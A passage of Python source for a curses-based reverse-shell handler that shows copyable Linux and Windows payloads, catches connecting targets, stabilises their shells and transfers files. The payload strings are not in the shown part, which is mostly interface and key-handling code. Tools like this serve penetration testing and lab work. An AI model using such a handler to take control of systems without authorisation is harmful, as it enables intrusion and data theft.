            self.scroll = max(0, min(self.scroll,
                                     max(len(all_lines) - avail, 0)))
            end = len(all_lines) - self.scroll
            start = max(end - avail, 0)
            for i, line in enumerate(all_lines[start:end]):
                self._put(row + i, 1, line)
            if pending and self.scroll == 0:
                self._put(row + (end - start), 1, pending, bold=True)
            if not self.scroll_mode:
                self._draw_input(h, w)
        elif self.payload:
            self._draw_payload_box(row, w)
        elif row < h - 4:
            self._put(row, 1, "press Ctrl+L for a linux payload or Ctrl+W "
                              "for windows", "dim")

        if self.msg and time.time() < self.msg_until:
            self._put(h - 2, 1, self.msg, "ok", bold=True)
        if self.mode == "shell" and self.scroll_mode:
            help_text = HELP_SCROLL
        elif self.mode == "shell":
            help_text = HELP_SHELL
        else:
            help_text = HELP_CTRL
        self.std.addnstr(h - 1, 0, help_text.ljust(w - 1), w - 1, curses.A_REVERSE)
        self.std.refresh()

    def _draw_payload_box(self, row, w):
        boxw = min(w - 2, max(30, w - 10))
        inner = boxw - 4
        header = " payload — Ctrl+C copies "
        top = "┌─" + header + "─" * max(boxw - 6 - len(header), 0) + "┐"
        self._put(row, 1, top[:w - 2], "info")
        row += 1
        for line in textwrap.wrap(self.payload, inner) or [self.payload]:
            self._put(row, 1, "│ " + line.ljust(inner))
            self._put(row, boxw - 2, "│", "info")
            row += 1
        self._put(row, 1, "└" + "─" * (boxw - 2) + "┘", "info")
        row += 1
        if row < self.std.getmaxyx()[0] - 3:
            self._put(row, 1, "the moment the target connects you drop straight "
                              "into the shell; a detached stable shell follows", "dim")

    # ---- key handling ----
    def sigint(self):
        if self.capture is not None:
            self.capture = None
            self.flash("capture cancelled")
            return
        if self.xfer is not None:
            sess = self.xfer.get("session")
            if sess is not None and sess.alive:
                sess.send(b"\x03")
            self._finish_transfer(False, "ERR cancelled")
            self.flash("transfer cancelled")
            return
        sess = self.active
        if sess is None or not sess.alive:
            self.flash("no connected shell")
            return
        sess.send(b"\x03")
        self.line = ""
        self.cpos = 0
        if sess.pty:
            self.flash("SIGINT sent")
        else:
            self.flash("SIGINT byte sent — no pty confirmed (Ctrl+T to stabilise)")

    def toggle_scroll(self):
        self.scroll_mode = not self.scroll_mode
        if not self.scroll_mode:
            self.scroll = 0
        self.flash("scroll mode — arrows/PgUp/PgDn/Home/End, Ctrl+O back"
                   if self.scroll_mode else "shell mode")

    def run(self):
        self.init_colors()
        self.std.keypad(True)
        curses.raw()  # ^C etc. must arrive as key codes, not signals
        self.std.nodelay(True)
        try:
            self.start_bridge()
        except OSError as exc:
            if self.name:
                sys.exit(f"{exc}")
            self.flash(f"CLI bridge disabled: {exc}")
        while True:
            try:
                self._accept()
                self._poll_sessions()
                self._bootstrap_tick()
                self._drain_http_events()
                self._capture_tick()
                self._xfer_tick()
                self._cli_accept()
                self._cli_read()
                self._cli_timeout()
            except Exception as exc:      # never let one bad event kill the TUI
                self.flash(f"internal: {exc}")
            sig = self._sig()
            if sig != self._last_sig:
                self._last_sig = sig
                self.draw()
            key = self.std.getch()
            if key == -1:
                time.sleep(0.03)
                continue
            if self.handle_key(key):
                break
        return 0

    def handle_key(self, key):
        """Returns True when the TUI should quit."""
        if key == curses.KEY_RESIZE:
            return False
        if key == 17:                 # Ctrl+Q
            return True
        if key == 14:                 # Ctrl+N — next session
            self.cycle_session()
            return False
        if key == 19:                 # Ctrl+S — toggle auto-stabilise
            self.auto_stable = not self.auto_stable
            self.flash("auto-stabilise ON — new raw shells get a detached pty shell"
                       if self.auto_stable else
                       "auto-stabilise OFF — Ctrl+T stabilises manually")
            return False
        if key == 20:                 # Ctrl+T — stabilise now
            msg = self.bootstrap(self.active, manual=True)
            self.flash(msg.replace("ERR ", "").replace("ok ", ""))
            return False

        if self.mode == "control":
            return self._key_control(key)
        if self.scroll_mode:
            return self._key_scroll(key)
        return self._key_shell(key)

    def _key_control(self, key):
        if key == 12:                 # Ctrl+L
            self.select("linux")
        elif key == 23:               # Ctrl+W
            self.select("win")
        elif key == 16:               # Ctrl+P
            self.prompt_port()
        elif key == 3:                # Ctrl+C — copy payload
            self.copy_clip()
        elif key == 18:               # Ctrl+R
            self.restart()
        elif key == 4:                # Ctrl+D — download
            if self.xfer_ready():
                self.prompt_download()
        elif key == 21:              # Ctrl+U — upload
            if self.xfer_ready():
                self.prompt_upload()
        elif key == 29:              # Ctrl+]
            self.mode = "shell"
        return False

    def _key_scroll(self, key):
        if key in (15, 27, ord("q")):  # Ctrl+O / Esc / q
            self.scroll_mode = False
            self.scroll = 0
            self.flash("shell mode")
        elif key == 29:
            self.mode = "control"
            self.scroll_mode = False
            self.scroll = 0
            self.flash("control mode")
        elif key == 3:
            self.scroll_mode = False
            self.scroll = 0
            self.sigint()
        elif key in SPECIAL_KEYS:
            if key in (curses.KEY_UP, curses.KEY_LEFT):
                self.scroll += 1
            elif key in (curses.KEY_DOWN, curses.KEY_RIGHT):
                self.scroll = max(self.scroll - 1, 0)
            elif key == curses.KEY_NPAGE:
                self.scroll = max(self.scroll - self.avail, 0)
            elif key == curses.KEY_PPAGE:
                self.scroll += self.avail
            elif key == curses.KEY_HOME:
                self.scroll = 10 ** 9
            elif key == curses.KEY_END:
                self.scroll = 0
        return False

    def _key_shell(self, key):
        if key == 29:                 # Ctrl+] — control mode
            self.mode = "control"
            self.scroll_mode = False
            self.scroll = 0
            self.flash("control mode")
        elif key == 15:               # Ctrl+O — scroll mode
            self.toggle_scroll()
        elif key == 3:                # Ctrl+C — SIGINT (or cancel transfer)
            self.sigint()
        elif key == 4:                # Ctrl+D — download
            if self.xfer_ready():
                self.prompt_download()
        elif key == 21:               # Ctrl+U — upload
            if self.xfer_ready():
                self.prompt_upload()
        elif key == 12:               # Ctrl+L — clear remote screen
            self.send(b"\x0c")
        elif key == 23:               # Ctrl+W — delete word
            self.delete_word()
        elif key == 1:                # Ctrl+A
            self.cpos = 0
        elif key == 5:                # Ctrl+E
            self.cpos = len(self.line)
        elif key == 11:               # Ctrl+K — kill to end
            self.line = self.line[:self.cpos]
        elif key == curses.KEY_LEFT:
            self.cpos = max(0, self.cpos - 1)
        elif key == curses.KEY_RIGHT:
            self.cpos = min(len(self.line), self.cpos + 1)
        elif key == curses.KEY_HOME:
            self.cpos = 0
        elif key == curses.KEY_END:
            self.cpos = len(self.line)
        elif key == curses.KEY_UP:
            self.hist_prev()
        elif key == curses.KEY_DOWN:
            self.hist_next()
        elif key in (127, curses.KEY_BACKSPACE):
            if self.cpos > 0:
                self.line = self.line[:self.cpos - 1] + self.line[self.cpos:]
                self.cpos -= 1
        elif key == curses.KEY_DC:
            if self.cpos < len(self.line):
                self.line = self.line[:self.cpos] + self.line[self.cpos + 1:]
        elif key in (10, 13):
            self.submit_line()
        elif key == 9:                # Tab
            self.tab_key()
        elif 32 <= key < 127:
            self.line = self.line[:self.cpos] + chr(key) + self.line[self.cpos:]
            self.cpos += 1
        return False

    def cleanup(self):
        self.stop_http()
        if self.cli_run is not None:
            self._cli_flush()
        for client in list(self.cli_clients):
            self._cli_drop(client)
        if self.cli_srv is not None:
            try:
                self.cli_srv.close()
            except OSError:
                pass
            self.cli_srv = None
        if getattr(self, "bridge_owned", False):
            try:
                os.unlink(self.bridge)
            except FileNotFoundError:
                pass
        self.stop_listener()
        if self.active is not None:
            try:
                self.std.move(self.std.getmaxyx()[0] - 1, 0)
            except curses.error:
                pass


def main():
    os.makedirs(PAYLOADS, exist_ok=True)
    args = sys.argv[1:]
    auto_stable = "--no-stable" not in args
    allow_http = "--no-http" not in args
    args = [a for a in args if a not in ("--no-stable", "--no-http")]
    name = args[0] if args else None

    def _run(std):
        app = App(std, name, auto_stable=auto_stable, allow_http=allow_http)
        try:
            app.run()
        finally:
            app.cleanup()

    curses.wrapper(_run)


if __name__ == "__main__":
    main()
